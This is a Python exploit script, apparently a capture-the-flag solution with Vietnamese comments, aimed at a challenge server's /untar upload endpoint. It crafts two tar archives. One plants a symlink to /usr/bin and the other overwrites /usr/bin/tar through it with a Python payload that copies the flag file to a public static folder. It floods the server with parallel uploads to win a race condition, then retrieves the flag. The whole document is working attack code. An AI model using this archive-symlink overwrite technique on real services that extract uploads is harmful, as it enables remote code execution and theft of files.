import tarfile
import io
import requests
import threading
import time

URL = "http://chall.blackpinker.com:20527" # Thay bằng URL thực tế của challenge

def create_payloads():
    # 1. Tạo tar1 (chứa Symlink trỏ đến /usr/bin)
    buf1 = io.BytesIO()
    with tarfile.open(fileobj=buf1, mode='w:gz') as tar: # Dùng w:gz để nén nhỏ qua mặt 1KB limit
        ti = tarfile.TarInfo('symdir')
        ti.type = tarfile.SYMTYPE
        ti.linkname = '/usr/bin'
        tar.addfile(ti)
    tar1_data = buf1.getvalue()

    # 2. Tạo tar2 (chứa mã độc Python sẽ đè lên /usr/bin/tar)
    payload_script = b'''#!/usr/local/bin/python3
import os, glob, shutil, sys
os.makedirs('/app/static', exist_ok=True)
flag_file = glob.glob('/flag-*.txt')[0]
shutil.copy(flag_file, '/app/static/flag.txt')
sys.exit(0)
'''
    buf2 = io.BytesIO()
    with tarfile.open(fileobj=buf2, mode='w:gz') as tar:
        ti = tarfile.TarInfo('symdir/tar')
        ti.size = len(payload_script)
        ti.mode = 0o777 # Cấp quyền thực thi (Executable)
        tar.addfile(ti, io.BytesIO(payload_script))
    tar2_data = buf2.getvalue()

    return tar1_data, tar2_data

def upload(file_data):
    try:
        requests.post(f"{URL}/untar", files={'file': ('payload.tar', file_data)})
    except:
        pass

def exploit():
    tar1, tar2 = create_payloads()
    
    print("[*] Bắn 20 luồng đồng thời để ép Race Condition...")
    threads = []
    # Gửi đan xen tar1 (tạo symlink) và tar2 (ghi đè file)
    for _ in range(10):
        threads.append(threading.Thread(target=upload, args=(tar1,)))
        threads.append(threading.Thread(target=upload, args=(tar2,)))
        
    for t in threads: t.start()
    for t in threads: t.join()

    print("[*] Trigger mã độc (gọi /untar thêm 1 lần để server chạy /usr/bin/tar của chúng ta)...")
    upload(tar1) # Upload file gì cũng được để server kích hoạt lệnh tar
    time.sleep(1)

    print("[*] Lấy cờ từ static folder...")
    r = requests.get(f"{URL}/static/flag.txt")
    if r.status_code == 200:
        print("[+] FLAG THU ĐƯỢC:", r.text.strip())
    else:
        print("[-] Chưa thành công, thử chạy lại script (Race condition cần đôi chút nhân phẩm).")

if __name__ == '__main__':
    exploit()